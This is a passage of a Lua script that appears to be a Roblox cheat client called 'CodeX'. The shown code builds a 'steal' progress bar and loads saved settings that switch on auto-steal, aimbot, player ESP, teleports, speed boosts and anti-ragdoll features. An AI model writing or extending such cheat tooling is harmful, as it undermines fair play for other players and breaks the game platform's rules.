    stealLbl.TextColor3=Color3.fromRGB(255,255,255); stealLbl.Font=Enum.Font.GothamBold; stealLbl.TextSize=compactLayout and 9 or 12
    stealLbl.TextXAlignment=Enum.TextXAlignment.Left; stealLbl.ZIndex=22

    local stateLbl=Instance.new("TextLabel",stealBarFrame)
    stateLbl.Size=UDim2.new(0,70,0,12); stateLbl.Position=UDim2.new(0,12,0,22)
    stateLbl.BackgroundTransparency=1; stateLbl.Text="OFF"
    stateLbl.TextColor3=Color3.fromRGB(255,255,255); stateLbl.TextSize=compactLayout and 7 or 9; stateLbl.Font=Enum.Font.GothamBold
    stateLbl.TextXAlignment=Enum.TextXAlignment.Left; stateLbl.ZIndex=22

    local perfLbl=Instance.new("TextLabel",stealBarFrame)
    perfLbl.Size=UDim2.new(0,compactLayout and 76 or 92,0,12); perfLbl.Position=UDim2.new(0,66,0,22)
    perfLbl.BackgroundTransparency=1; perfLbl.Text="FPS --  /  --ms"
    perfLbl.TextColor3=Color3.fromRGB(255,255,255); perfLbl.TextSize=compactLayout and 7 or 9; perfLbl.Font=Enum.Font.GothamBold
    perfLbl.TextXAlignment=Enum.TextXAlignment.Center; perfLbl.ZIndex=22

    
    local pctLbl=Instance.new("TextLabel",stealBarFrame)
    pctLbl.Size=UDim2.new(0,42,0,14); pctLbl.Position=UDim2.new(0,24,0,3)
    pctLbl.BackgroundTransparency=1; pctLbl.Text="0%"
    pctLbl.TextColor3=Color3.fromRGB(255,255,255); pctLbl.Font=Enum.Font.GothamBlack; pctLbl.TextSize=compactLayout and 9 or 12
    pctLbl.TextXAlignment=Enum.TextXAlignment.Left; pctLbl.ZIndex=22
    -- The source bar's avatar card, moved to the right as requested.
    local avatarCard=Instance.new("Frame",stealBarFrame)
    local avatarSize=compactLayout and 32 or 38
    avatarCard.Size=UDim2.fromOffset(avatarSize,avatarSize); avatarCard.Position=UDim2.new(1,-avatarSize-7,.5,-avatarSize*.5)
    avatarCard.BackgroundColor3=Color3.fromRGB(2,2,5); avatarCard.BorderSizePixel=0; avatarCard.ClipsDescendants=true; avatarCard.ZIndex=23
    Instance.new("UICorner",avatarCard).CornerRadius=UDim.new(1,0)
    local avatarStroke=Instance.new("UIStroke",avatarCard); avatarStroke.Thickness=1.7; avatarStroke.Color=_GACC.accent
    local avatarGrad=Instance.new("UIGradient",avatarStroke); avatarGrad.Color=_gAccentGrad(0)
    local avatarImage=Instance.new("ImageLabel",avatarCard)
    avatarImage.Size=UDim2.fromScale(1,1); avatarImage.BackgroundTransparency=1
    avatarImage.Image="rbxthumb://type=AvatarHeadShot&id="..LP.UserId.."&w=150&h=150"
    avatarImage.ScaleType=Enum.ScaleType.Crop; avatarImage.ZIndex=24
    local radiusLbl=Instance.new("TextLabel",stealBarFrame)
    radiusLbl.Name="Radius"
    radiusLbl.Size=UDim2.new(0,150,0,14)
    radiusLbl.Position=UDim2.new(1,-avatarSize-158,0,5)
    radiusLbl.BackgroundTransparency=1
    radiusLbl.Text="Radius: "..tostring(getStealModeConfig().radius or 63)
    radiusLbl.TextColor3=Color3.fromRGB(255,255,255)
    radiusLbl.Font=Enum.Font.GothamBold
    radiusLbl.TextSize=compactLayout and 9 or 11
    radiusLbl.TextXAlignment=Enum.TextXAlignment.Right
    radiusLbl.ZIndex=22
    local discordBarLbl=Instance.new("TextLabel",stealBarFrame)
    discordBarLbl.Name="Discord"
    discordBarLbl.Size=UDim2.new(0,150,0,14)
    discordBarLbl.Position=UDim2.new(1,-avatarSize-170,0,22)
    discordBarLbl.BackgroundTransparency=1
    discordBarLbl.Text="discord.gg/CodeXDuels"
    discordBarLbl.TextColor3=Color3.fromRGB(190,190,200)
    discordBarLbl.Font=Enum.Font.GothamBold
    discordBarLbl.TextSize=compactLayout and 7 or 9
    discordBarLbl.TextXAlignment=Enum.TextXAlignment.Right
    discordBarLbl.ZIndex=22
    -- Every status label receives the selected theme's moving shimmer.
    local textShimmers={}
    local function addTextShimmer(label)
        local grad=Instance.new("UIGradient",label); grad.Color=_gAccentGrad(0); grad.Rotation=0
        table.insert(textShimmers,grad)
    end
    addTextShimmer(stealLbl); addTextShimmer(stateLbl); addTextShimmer(perfLbl); addTextShimmer(pctLbl)
    addTextShimmer(radiusLbl); addTextShimmer(discordBarLbl)

    
    local track=Instance.new("Frame",stealBarFrame)
    -- Stop the Adapt-style track before the avatar card so the fill never
    -- disappears underneath the player card.
    track.Size=UDim2.new(1,-avatarSize-18,0,12); track.Position=UDim2.new(0,9,1,-17)
    track.BackgroundColor3=Color3.fromRGB(22,22,34); track.BackgroundTransparency=0; track.BorderSizePixel=0; track.ZIndex=21
    Instance.new("UICorner",track).CornerRadius=UDim.new(0,4)

    
    local fillLine=Instance.new("Frame",track)
    fillLine.Size=UDim2.new(0,0,1,0); fillLine.Position=UDim2.new(0,0,0,0)
    fillLine.BackgroundColor3=_GACC.accent; fillLine.BorderSizePixel=0; fillLine.ZIndex=22
    Instance.new("UICorner",fillLine).CornerRadius=UDim.new(0,4)
    local fillGrad=Instance.new("UIGradient",fillLine)
    fillGrad.Color=_gAccentGrad(0)
    table.insert(_themeExtRefs,{callback=function(thm)
        pcall(function() stealBarFrame.BackgroundColor3=Color3.fromRGB(8,8,14) end)
        pcall(function() fillLine.BackgroundColor3=thm.accent end)
        pcall(function() fillGrad.Color=_gAccentGrad(0) end)
        pcall(function() sideAccent.BackgroundColor3=thm.accent end)
        pcall(function() avatarStroke.Color=thm.accent;avatarGrad.Color=_gAccentGrad(0) end)
        pcall(function() radiusLbl.TextColor3=Color3.fromRGB(255,255,255);discordBarLbl.TextColor3=Color3.fromRGB(190,190,200) end)
        for _,grad in ipairs(textShimmers) do pcall(function() grad.Color=_gAccentGrad(0) end) end
    end})

    
    task.spawn(function()
        local lastPct=0
        while fillLine and fillLine.Parent do
            local now=tick()
            local pct=0
            local ready=false
            if Steal.AutoStealEnabled then
                if stealMode=="op" and SemiSteal.State.active then
                    pct=math.clamp(tonumber(SemiSteal.State.progress) or 0,0,1); ready=true
                elseif stealMode=="semiInsta" and isStealing and stealStartTime then
                    pct=math.clamp(tonumber(semiInstaProgress) or 0,0,1); ready=true
                elseif stealMode=="normal" and isStealing and stealStartTime then
                    pct=math.clamp((now-stealStartTime)/getStealModeConfig().holdMax,0,1); ready=true
                end
            end
            if ragdollStealTimeEnabled and ragdollStealPaused and ready then
                if stealMode=="semiInsta" then
                    local semiCfg=getStealModeConfig("semiInsta")
                    pct=SEMI_INSTA_STEAL_PERCENT[semiCfg.preset] or SEMI_INSTA_STEAL_PERCENT["73"]
                else
                    pct=.75
                end
            end
            lastPct=lastPct+(pct-lastPct)*0.5
            if math.abs(lastPct-pct)<0.005 then lastPct=pct end
            fillLine.Size=UDim2.new(lastPct,0,1,0)
            fillGrad.Color=_gAccentGrad(now)
            local shimmerOffset=math.sin(now*.65)*.55
            fillGrad.Offset=Vector2.new(shimmerOffset,0)
            avatarGrad.Color=_gAccentGrad(now);avatarGrad.Rotation=0
            avatarGrad.Offset=Vector2.new(shimmerOffset,0)
            for _,grad in ipairs(textShimmers) do
                grad.Color=_gAccentGrad(now);grad.Offset=Vector2.new(shimmerOffset,0)
            end
            pctLbl.Text=math.floor(pct*100).."%"
            radiusLbl.Text="Radius: "..tostring(getStealModeConfig().radius or 63)
            if not Steal.AutoStealEnabled then
                stateLbl.Text="OFF"
            elseif ready then
                stateLbl.Text=stealMode=="op" and "SEMI HOLD" or (stealMode=="semiInsta" and "SEMI INSTA HOLD" or "STEALING")
            else
                stateLbl.Text="SEARCHING"
            end
            stateLbl.TextColor3=Color3.fromRGB(255,255,255)
            perfLbl.Text="FPS "..tostring(_perfFps).."  /  "..tostring(_perfPing).."ms"
            
            if ready then
                dot.BackgroundColor3=_GACC.accent
                stealWhiteGlow.BackgroundTransparency=.76
            else
                dot.BackgroundColor3=Color3.fromRGB(55,58,75)
                stealWhiteGlow.BackgroundTransparency=1
            end
            
            sbStroke.Color=ready and _GACC.accentDark or Color3.fromRGB(38,40,52)
            task.wait(0.016)
        end
    end)

    
    local dragStart2,dragStartPos2,dragging2=nil,nil,false
    stealBarFrame.InputBegan:Connect(function(input)
        if uiLocked then return end
        if input.UserInputType==Enum.UserInputType.MouseButton1 or input.UserInputType==Enum.UserInputType.Touch then
            dragging2=true;dragStart2=input.Position;dragStartPos2=stealBarFrame.Position
            input.Changed:Connect(function()
                if input.UserInputState==Enum.UserInputState.End then
                    dragging2=false
                    if saveConfig then saveConfig() end
                end
            end)
        end
    end)
    UIS.InputChanged:Connect(function(input)
        if uiLocked then dragging2=false;return end
        if dragging2 and (input.UserInputType==Enum.UserInputType.MouseMovement or input.UserInputType==Enum.UserInputType.Touch) then
            local delta=input.Position-dragStart2
            stealBarFrame.Position=UDim2.new(dragStartPos2.X.Scale,dragStartPos2.X.Offset+delta.X,dragStartPos2.Y.Scale,dragStartPos2.Y.Offset+delta.Y)
        end
    end)
end
createStealBar()



pcall(function()
    if not(isfile and isfile("CodeXCC.json")) then return end
    local ok,d=pcall(function() return HS:JSONDecode(readfile("CodeXCC.json")) end)
    if not(ok and type(d)=="table") then return end
    if type(d.stealBarPosition)=="table" and stealBarFrame then
        local position=d.stealBarPosition
        if type(position.xScale)=="number" and type(position.xOffset)=="number"
            and type(position.yScale)=="number" and type(position.yOffset)=="number" then
            stealBarFrame.Position=UDim2.new(position.xScale,position.xOffset,position.yScale,position.yOffset)
        end
    end
    if type(d.normalSpeed)=="number" and d.normalSpeed>0 then NS=d.normalSpeed end
    if d.carrySpeedScaleVersion==2 and type(d.carrySpeedInternal)=="number" and d.carrySpeedInternal>0 then
        CS=d.carrySpeedInternal
    elseif type(d.carrySpeed)=="number" and d.carrySpeed>0 then
        -- Migrate the old mapped/CFrame config using its visible carry speed.
        CS=d.carrySpeed
    else
        CS=30
    end
    if type(d.laggerSpeed)=="number" and d.laggerSpeed>0 then LAGGER_SPEED=d.laggerSpeed end
    if type(d.laggerCarrySpeed)=="number" and d.laggerCarrySpeed>0 then LAGGER_CARRY_SPEED=d.laggerCarrySpeed end
    if type(d.carrySpeedActive)=="boolean" then carrySpeedActive=d.carrySpeedActive end
    if type(d.laggerModeEnabled)=="boolean" then laggerModeEnabled=d.laggerModeEnabled end
    if type(d.laggerCarryActive)=="boolean" then laggerCarryActive=d.laggerCarryActive end
    if laggerCarryActive then carrySpeedActive=false;laggerModeEnabled=false
    elseif laggerModeEnabled then carrySpeedActive=false end
    _GACC.manualCarryMode=carrySpeedActive
    autoSwitchSpeedEnabled=false
    _GACC.autoCarrySpeedEnabled=false
    _GACC.autoCarryEnemyBaseEnabled=false
    if type(d.antiRagdoll)=="boolean" then antiRagdollEnabled=d.antiRagdoll end
    if d.antiRagdollMode=="No Splat" or d.antiRagdollMode=="No Splatter" then antiRagdollMode="No Splat"
    elseif d.antiRagdollMode=="Splat" or d.antiRagdollMode=="Splatter" then antiRagdollMode="Splat" end
    if type(d.antiDie)=="boolean" then antiDieEnabled=d.antiDie end
    if type(d.antiFling)=="boolean" then antiFlingEnabled=d.antiFling end
    if type(d.galaxyEnabled)=="boolean" then galaxyEnabled=d.galaxyEnabled end
    if type(d.galaxyGravityPercent)=="number" then galaxyGravityPercent=math.clamp(d.galaxyGravityPercent,25,130) end
    if type(d.blueBallsAura)=="boolean" then blueBallsAuraEnabled=d.blueBallsAura end
    if type(d.blackBallsAura)=="boolean" then blackBallsAuraEnabled=d.blackBallsAura end
    if type(d.greenHornAura)=="boolean" then greenHornAuraEnabled=d.greenHornAura end
    if type(d.voidHornAura)=="boolean" then voidHornAuraEnabled=d.voidHornAura end
    if type(d.pinkHornAura)=="boolean" then pinkHornAuraEnabled=d.pinkHornAura end
    if type(d.infernoHornAura)=="boolean" then infernoHornAuraEnabled=d.infernoHornAura end
    if type(d.codexBatSkin)=="string" then
        codexBatSkin=d.codexBatSkin=="INFERNO" and "BLACK SWORD" or d.codexBatSkin
    end
    if type(d.minecraftTextures)=="boolean" then minecraftTexturesEnabled=d.minecraftTextures end
    if type(d.aimbotV2Speed)=="number" then
        aimbotV2Speed=math.clamp(d.aimbotV2Speed,1,250)
    elseif type(d.batV2Speed)=="number" then
        aimbotV2Speed=math.clamp(d.batV2Speed,1,250)
    end
    if type(d.autoBatSpeed)=="number" then
        autoBatSpeed=math.clamp(d.autoBatSpeed,1,250)
    elseif type(d.batAimbotSpeed)=="number" then
        autoBatSpeed=math.clamp(d.batAimbotSpeed,1,250)
    end
    if d.afterDropActionMode=="Off" or d.afterDropActionMode=="Bat Aimbot" or d.afterDropActionMode=="Bat TP" then
        afterDropActionMode=d.afterDropActionMode
    elseif d.afterDrop=="Off" or d.afterDrop=="Bat Aimbot" or d.afterDrop=="Bat TP" then
        afterDropActionMode=d.afterDrop
    end
    if type(d.afterDropActionEnabled)=="boolean" then
        afterDropActionEnabled=d.afterDropActionEnabled
    else
        afterDropActionEnabled=afterDropActionMode~="Off"
    end
    if not afterDropActionEnabled then afterDropActionMode="Off" end
    if type(d.aimbotV2Enabled)=="boolean" then
        aimbotV2Enabled=d.aimbotV2Enabled
    elseif type(d.batV2Enabled)=="boolean" then
        aimbotV2Enabled=d.batV2Enabled
    end
    if type(d.mirrorTpDownEnabled)=="boolean" then
        mirrorTpDownEnabled=d.mirrorTpDownEnabled
    elseif type(d.mirrorTPDownEnabled)=="boolean" then
        mirrorTpDownEnabled=d.mirrorTPDownEnabled
    end
    if d.espMode=="Off" or d.espMode=="Outline" or d.espMode=="Full"
        or d.espMode=="Box Outline" or d.espMode=="Box Full"
        or d.espMode=="Character Outline" or d.espMode=="Character Full" then
        espMode=d.espMode=="Outline" and "Box Outline" or (d.espMode=="Full" and "Box Full" or d.espMode)
        espPlayersEnabled=espMode~="Off"
    elseif type(d.espPlayers)=="boolean" then
        espPlayersEnabled=d.espPlayers;espMode=espPlayersEnabled and "Character Full" or "Off"
    elseif type(d.espPlayersEnabled)=="boolean" then
        espPlayersEnabled=d.espPlayersEnabled;espMode=espPlayersEnabled and "Character Full" or "Off"
    elseif type(d.espEnabled)=="boolean" then
        espPlayersEnabled=d.espEnabled;espMode=espPlayersEnabled and "Character Full" or "Off"
    end
    if type(d.espLines)=="boolean" then espLinesEnabled=d.espLines end
    if type(d.enemyAvatars)=="boolean" then
        enemyAvatarsEnabled=d.enemyAvatars
    elseif type(d.enemyAvatarEnabled)=="boolean" then
        enemyAvatarsEnabled=d.enemyAvatarEnabled
    end
    if type(d.infiniteJump)=="boolean" then infJumpEnabled=d.infiniteJump end
    if type(d.infJumpMode)=="string" then infJumpMode=d.infJumpMode end
    if type(d.medusaCounter)=="boolean" then medusaCounterEnabled=d.medusaCounter end
    if type(d.batCounter)=="boolean" then batCounterEnabled=d.batCounter end
    if type(d.autoStealEnabled)=="boolean" then Steal.AutoStealEnabled=d.autoStealEnabled end
    if d.stealMode=="semi" then stealMode="op"
    elseif d.stealMode=="insta" then stealMode="semiInsta"
    elseif type(d.stealMode)=="string" and (d.stealMode=="normal" or d.stealMode=="op" or d.stealMode=="semiInsta") then stealMode=d.stealMode end
    local savedModes=type(d.stealModes)=="table" and d.stealModes or {}
    local function loadModeSetting(mode,key,minimum,maximum)
        local value=savedModes[mode] and savedModes[mode][key]
        if type(value)=="number" then
            STEAL_MODE_CONFIG[mode][key]=math.clamp(value,minimum,maximum)
        end
    end
    loadModeSetting("normal","radius",1,500)
    loadModeSetting("normal","holdMin",.1,20)
    loadModeSetting("normal","holdMax",.1,20)
    loadModeSetting("normal","scanRadius",1,500)
    loadModeSetting("normal","fireRadius",1,500)
    loadModeSetting("op","radius",1,500)
    loadModeSetting("op","holdMin",.1,10)
    loadModeSetting("op","holdMax",.1,20)
    loadModeSetting("op","scanRadius",1,500)
    loadModeSetting("op","fireRadius",1,500)
    loadModeSetting("semiInsta","radius",1,500)
    loadModeSetting("semiInsta","scanRadius",1,500)
    STEAL_MODE_CONFIG.semiInsta.scanRadius=STEAL_MODE_CONFIG.semiInsta.radius
    STEAL_MODE_CONFIG.semiInsta.duration=1.3
    local savedSemiInsta=savedModes.semiInsta
    if type(savedSemiInsta)=="table" and SEMI_INSTA_STEAL_PERCENT[tostring(savedSemiInsta.preset)] then
        STEAL_MODE_CONFIG.semiInsta.preset=tostring(savedSemiInsta.preset)
    end
    -- Migrate settings written by the previous two-mode UI.
    if type(d.grabRadius)=="number" and not savedModes.normal then STEAL_MODE_CONFIG.normal.radius=math.clamp(d.grabRadius,1,500) end
    local savedOPRange=d.opStealRange or d.semiStealRange
    local savedOPPrime=d.opPrimeRange or d.semiPrimeRange
    if type(savedOPRange)=="number" and not savedModes.op then STEAL_MODE_CONFIG.op.radius=math.clamp(savedOPRange,1,500);STEAL_MODE_CONFIG.op.fireRadius=STEAL_MODE_CONFIG.op.radius end
    if type(savedOPPrime)=="number" and not savedModes.op then STEAL_MODE_CONFIG.op.scanRadius=math.clamp(savedOPPrime,1,500) end
    if type(d.opHoldMin)=="number" and not savedModes.op then STEAL_MODE_CONFIG.op.holdMin=math.clamp(d.opHoldMin,.1,10) end
    if type(d.opHoldMax)=="number" and not savedModes.op then STEAL_MODE_CONFIG.op.holdMax=math.clamp(d.opHoldMax,.1,20) end
    STEAL_MODE_CONFIG.semiInsta.fireRadius=9
    STEAL_MODE_CONFIG.semiInsta.entryDelay=0
    if STEAL_MODE_CONFIG.normal.holdMax<STEAL_MODE_CONFIG.normal.holdMin then STEAL_MODE_CONFIG.normal.holdMax=STEAL_MODE_CONFIG.normal.holdMin end
    if STEAL_MODE_CONFIG.op.holdMax<STEAL_MODE_CONFIG.op.holdMin then STEAL_MODE_CONFIG.op.holdMax=STEAL_MODE_CONFIG.op.holdMin end
    syncActiveStealSettings()
    if type(d.autoSwing)=="boolean" then autoSwingEnabled=d.autoSwing end
    if type(d.unwalkEnabled)=="boolean" then unwalkEnabled=d.unwalkEnabled end
    if type(d.antiLag)=="boolean" then antiLagEnabled=d.antiLag end
    if type(d.stretchRez)=="boolean" then stretchRezEnabled=d.stretchRez end
    if type(d.autoTPEnabled)=="boolean" then autoTPEnabled=d.autoTPEnabled end
    if type(d.autoTPHeight)=="number" then autoTPHeight=d.autoTPHeight end
    if type(d.fovValue)=="number" then fovValue=d.fovValue end
    if type(d.fovIndex)=="number" then fovIndex=d.fovIndex end
    if type(d.skyTheme)=="string" and isAvailableSkyTheme(d.skyTheme) then
        currentSkyTheme=d.skyTheme
    end
    if type(d.autoMoveSwing)=="boolean" then autoMoveSwingEnabled=d.autoMoveSwing end
    if type(d.autoMoveSwingInterval)=="number" then autoMoveSwingInterval=d.autoMoveSwingInterval end
    if type(d.ragdollGui)=="boolean" then ragdollGuiEnabled=d.ragdollGui end
    if type(d.mobileButtonsEnabled)=="boolean" then mobileButtonsEnabled=d.mobileButtonsEnabled end
    if type(d.mobileButtonsSize)=="number" then mobileButtonsSize=math.clamp(math.floor(d.mobileButtonsSize+.5),44,110) end
    if type(d.mobileButtonsLocked)=="boolean" then mobileButtonsLocked=d.mobileButtonsLocked end
    if type(d.mobileButtonsGrouped)=="boolean" then _GACC.mobileButtonsGrouped=d.mobileButtonsGrouped end
    if type(d.mobileButtonPositions)=="table" then _GACC.mobileButtonPositions=d.mobileButtonPositions end
    if type(d.mobileGroupPosition)=="table" then _GACC.mobileGroupPosition=d.mobileGroupPosition end
    if type(d.circleButtonsEnabled)=="boolean" then circleButtonsEnabled=d.circleButtonsEnabled end
    -- Prefer the renamed durable field, while continuing to accept configs
    -- written by the original mobile-controls implementation.
    if type(d.perButtonDragEnabled)=="boolean" then perButtonDragEnabled=d.perButtonDragEnabled
    elseif type(d.perButtonDrag)=="boolean" then perButtonDragEnabled=d.perButtonDrag end
    if type(d.mobileButtonVisibility)=="table" then
        for id,visible in pairs(d.mobileButtonVisibility) do
            if mobileButtonVisibility[id]~=nil and type(visible)=="boolean" then mobileButtonVisibility[id]=visible end
        end
    end
    if type(d.introEnabled)=="boolean" then introSoundEnabled=d.introEnabled end
    if type(d.introSongIndex)=="number" then introSongIndex=math.max(1,math.floor(d.introSongIndex)) end
    if type(d.animEnabled)=="boolean" then animEnabled=d.animEnabled end
    if type(d.noCamCollisionEnabled)=="boolean" then noCamCollisionEnabled=d.noCamCollisionEnabled end
    if type(d.guiLocked)=="boolean" then guiLocked=d.guiLocked end
    if type(d.guiScaleValue)=="number" then guiScaleValue=math.clamp(d.guiScaleValue,.5,1.5) end
    if type(d.progressBarScaleValue)=="number" then progressBarScaleValue=math.clamp(d.progressBarScaleValue,.5,1.5) end
    local savedPack=type(d.animationPack)=="string" and d.animationPack or d.animPack
    if type(savedPack)=="string" then _GACC.extras.setPack(savedPack,false) end
    if type(d.headlessEnabled)=="boolean" then _GACC.extras.setHeadless(d.headlessEnabled) end
    if type(d.korbloxEnabled)=="boolean" then _GACC.extras.setKorblox(d.korbloxEnabled) end
    if type(d.bodyLockEnabled)=="boolean" then _GACC.extras.setBodyLockState(d.bodyLockEnabled) end
    if type(d.bodyLockRadius)=="number" then _GACC.extras.setBodyLockRadius(d.bodyLockRadius) end
    if type(d.autoResetOnDeath)=="boolean" then _GACC.extras.setAutoResetState(d.autoResetOnDeath) end
    if type(d.autoSwitchSpeed)=="boolean" then autoSwitchSpeedEnabled=d.autoSwitchSpeed end
    if type(d.safeModeEnabled)=="boolean" then _GACC.safeModeEnabled=d.safeModeEnabled end
    if type(d.autoCarrySpeedEnabled)=="boolean" then _GACC.autoCarrySpeedEnabled=d.autoCarrySpeedEnabled end
    if type(d.autoCarryEnemyBase)=="boolean" then
        _GACC.autoCarryEnemyBaseEnabled=d.autoCarryEnemyBase
    elseif type(d.softAutoCarrySpeedEnabled)=="boolean" then
        -- Migrate the removed Soft Carry switch to the Vynx-style base mode.
        _GACC.autoCarryEnemyBaseEnabled=d.softAutoCarrySpeedEnabled
    elseif d.autoCarryMode=="soft" then
        _GACC.autoCarryEnemyBaseEnabled=true
    end
    if type(d.autoCarryEnemyBaseRange)=="number" then
        _GACC.autoCarryEnemyBaseRange=math.clamp(d.autoCarryEnemyBaseRange,5,150)
    end
    if type(d.ragdollStealTimeEnabled)=="boolean" then ragdollStealTimeEnabled=d.ragdollStealTimeEnabled end
    if type(d.antiE01)=="boolean" then antiE01Enabled=d.antiE01 end
    -- Reload visual preferences here as well as during the early bootstrap.
    -- This keeps older config files and late-created GUI surfaces in sync.
    backgroundEnabled=true
    if type(d.backgroundIndex)=="number" and BACKGROUND_OPTIONS[math.floor(d.backgroundIndex)] then
        backgroundIndex=math.floor(d.backgroundIndex)
    end
    fallingStarsEnabled=true
    backgroundStarsMode="Matrix"
    if not BACKGROUND_OPTIONS[backgroundIndex] then backgroundIndex=1 end
    -- The right-side tab rail is the permanent main GUI layout.
    tabsLayout="SIDEBAR"
    local loadedVisualTheme=THEME_DEFS[currentColorTheme]
    if loadedVisualTheme then
        _GACC.accent=loadedVisualTheme.accent; _GACC.accentDark=loadedVisualTheme.accentDark
        _GACC.accentBg=loadedVisualTheme.accentBg; _GACC.accentHover=loadedVisualTheme.accentHover
        _GACC.accentRowHover=loadedVisualTheme.accentRowHover
        _G.__CODEXCC_THEME_NAME=currentColorTheme
    end
    _GACC.safeModeActive=false
end)


pcall(function()
    task.spawn(function() task.wait(.5); _GACC.extras.applyPack(_GACC.extras.getPack()) end)
    if _GACC.extras.getHeadless() or _GACC.extras.getKorblox() then task.spawn(function() task.wait(.3); local char=LP.Character; if char then _GACC.extras.onCharacter(char) end end) end
    if _GACC.extras.getBodyLock() then task.spawn(function() task.wait(.3); _GACC.extras.startBodyLock() end) end
    if noCamCollisionEnabled then task.spawn(function() task.wait(.3);enableNoCamCollision() end) end
    if _GACC.extras.getAutoReset() then task.spawn(function() task.wait(.3); _GACC.extras.setupAutoReset() end) end
    if antiLagEnabled then task.spawn(function() task.wait(1); if enableAntiLag then enableAntiLag() end end) end
    if stretchRezEnabled then task.spawn(function() task.wait(0.5); if enableStretchRez then enableStretchRez() end end) end
    if antiRagdollEnabled then task.spawn(function() task.wait(0.5); if startAntiRagdoll then startAntiRagdoll() end end) end
    if antiDieEnabled then task.spawn(function() task.wait(0.5); if antiDieEnabled and _G.__CODEXCC_ACTIVE_INSTANCE==_CODEXCC_INSTANCE and startAntiDie then startAntiDie() end end) end
    if antiFlingEnabled then task.spawn(function() task.wait(0.5); if antiFlingEnabled and _G.__CODEXCC_ACTIVE_INSTANCE==_CODEXCC_INSTANCE and startAntiFling then startAntiFling() end end) end
    if galaxyEnabled then task.spawn(function() task.wait(0.5); if galaxyEnabled and _G.__CODEXCC_ACTIVE_INSTANCE==_CODEXCC_INSTANCE and startGalaxy then startGalaxy() end end) end
    if blueBallsAuraEnabled then task.spawn(function() task.wait(0.6); startBlueBallsAura() end) end
    if blackBallsAuraEnabled then task.spawn(function() task.wait(0.6); startBlackBallsAura() end) end
    if greenHornAuraEnabled then task.spawn(function() task.wait(0.6); HornAura.start("green") end) end
    if voidHornAuraEnabled then task.spawn(function() task.wait(0.6); HornAura.start("void") end) end
    if pinkHornAuraEnabled then task.spawn(function() task.wait(0.6); HornAura.start("pink") end) end
    if infernoHornAuraEnabled then task.spawn(function() task.wait(0.6); HornAura.start("inferno") end) end
    if codexBatSkin~="NONE" then task.spawn(function() task.wait(0.8); applyCodeXBatSkin(codexBatSkin,char) end) end
    if minecraftTexturesEnabled then task.spawn(function() task.wait(0.8); setMinecraftTextures(true) end) end
    if antiE01Enabled then task.spawn(function() task.wait(0.5); if startAntiE01 then startAntiE01() end end) end
    if infJumpEnabled then task.spawn(function() task.wait(0.5); if setInfJumpInternal then setInfJumpInternal(true) end end) end
    if Steal.AutoStealEnabled then task.spawn(function() task.wait(1); if startAutoSteal then startAutoSteal() end end) end
    if _GACC.autoCarryEnemyBaseEnabled then task.spawn(function() task.wait(0.5); if _GACC.startAutoCarryEnemyBase then _GACC.startAutoCarryEnemyBase() end end) end
    if batCounterEnabled then task.spawn(function() task.wait(1); if startBatCounter then startBatCounter() end end) end
    if medusaCounterEnabled then task.spawn(function() task.wait(1); local char=LP.Character; if char and setupMedusa then setupMedusa(char) end end) end
    if autoTPEnabled then task.spawn(function() task.wait(0.5); if startAutoTP then startAutoTP() end end) end
    if espPlayersEnabled then task.spawn(function() task.wait(0.5); if setESP then setESP(espMode) end end) end
    if espLinesEnabled then task.spawn(function() task.wait(0.5); startESPLines() end) end
    if enemyAvatarsEnabled then task.spawn(function() task.wait(0.5); if startEnemyAvatars then startEnemyAvatars() end end) end
    if aimbotV2Enabled then task.spawn(function() task.wait(0.5); if startAimbotV2 then startAimbotV2() end end) end
    if mirrorTpDownEnabled then task.spawn(function() task.wait(0.5); if startMirrorTpDown then startMirrorTpDown() end end) end
    if currentSkyTheme and currentSkyTheme ~= "" then task.spawn(function() task.wait(1); if CandyApplyCustomSky then CandyApplyCustomSky(currentSkyTheme) end end) end
end)


local GuiToggleSetters = {}


local function _buildGuiScope()

    local GuiRefs = {}
    local SettingsPanelRef=nil
    
    local _thm0 = THEME_DEFS[currentColorTheme]
    local _ACC = {accent=_thm0.accent,accentDark=_thm0.accentDark,accentBg=_thm0.accentBg,accentHover=_thm0.accentHover,accentRowHover=_thm0.accentRowHover}
    
    local _themeSeps,_themeScrollbars,_themeSectRefs,_themeTabBtns={},{},{},{}
    local _themeTabInds,_themeActBtns,_themeKbLabels,_themeSwatchStrokes={},{},{},{}
    local _themeToggleRefs,_themeOutlineRefs,_themeSlotTextRefs,_themeInputRefs={},{},{},{}
    local applyColorTheme 
    local C={
        bg=Color3.fromRGB(6,6,6), bgDark=Color3.fromRGB(3,3,3), row=Color3.fromRGB(16,16,16),
        input=Color3.fromRGB(16,16,16), blue=_ACC.accent, blueDim=Color3.fromRGB(70,70,70),
        blueDark=Color3.fromRGB(22,22,22), text=Color3.fromRGB(255,255,255), textDim=Color3.fromRGB(160,160,160),
        textMuted=Color3.fromRGB(100,100,100), white=Color3.fromRGB(255,255,255), divider=Color3.fromRGB(32,32,32),
        green=Color3.fromRGB(80,220,120),
        yellow=Color3.fromRGB(255,220,0), yellowDim=Color3.fromRGB(160,130,0),
        accent=_ACC.accent, accentDark=_ACC.accentDark, accentBg=_ACC.accentBg,
        accentHover=_ACC.accentHover, accentRowHover=_ACC.accentRowHover,
    }

    local function guiCorner(p,r) local c=Instance.new("UICorner");c.CornerRadius=UDim.new(0,r or 10);c.Parent=p;return c end
    local function guiStroke(p,col,t)
        local s=Instance.new("UIStroke");s.Color=col or Color3.fromRGB(60,60,70);s.Thickness=t or 1;s.Parent=p
        table.insert(_themeOutlineRefs,s)
        return s
    end
    local function tw(obj,props,ti) TweenService:Create(obj,ti or TweenInfo.new(0.22,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),props):Play() end
    
    local function _accentGrad(t)
        local a=_ACC.accent; local d=_ACC.accentDark
        local pulse=math.sin(t*0.25)*0.14
        local aR=math.clamp(math.floor(a.R*255*(1+pulse)),0,255)
        local aG=math.clamp(math.floor(a.G*255*(1+pulse)),0,255)
        local aB=math.clamp(math.floor(a.B*255*(1+pulse)),0,255)
        local dR=math.clamp(math.floor(d.R*255*(0.75+pulse*0.25)),0,255)
        local dG=math.clamp(math.floor(d.G*255*(0.75+pulse*0.25)),0,255)
        local dB=math.clamp(math.floor(d.B*255*(0.75+pulse*0.25)),0,255)
        return ColorSequence.new({
            ColorSequenceKeypoint.new(0,   Color3.fromRGB(dR,dG,dB)),
            ColorSequenceKeypoint.new(0.3, Color3.fromRGB(aR,aG,aB)),
            ColorSequenceKeypoint.new(0.6, Color3.fromRGB(255,255,255)),
            ColorSequenceKeypoint.new(0.82,Color3.fromRGB(aR,aG,aB)),
            ColorSequenceKeypoint.new(1,   Color3.fromRGB(dR,dG,dB)),
        })
    end
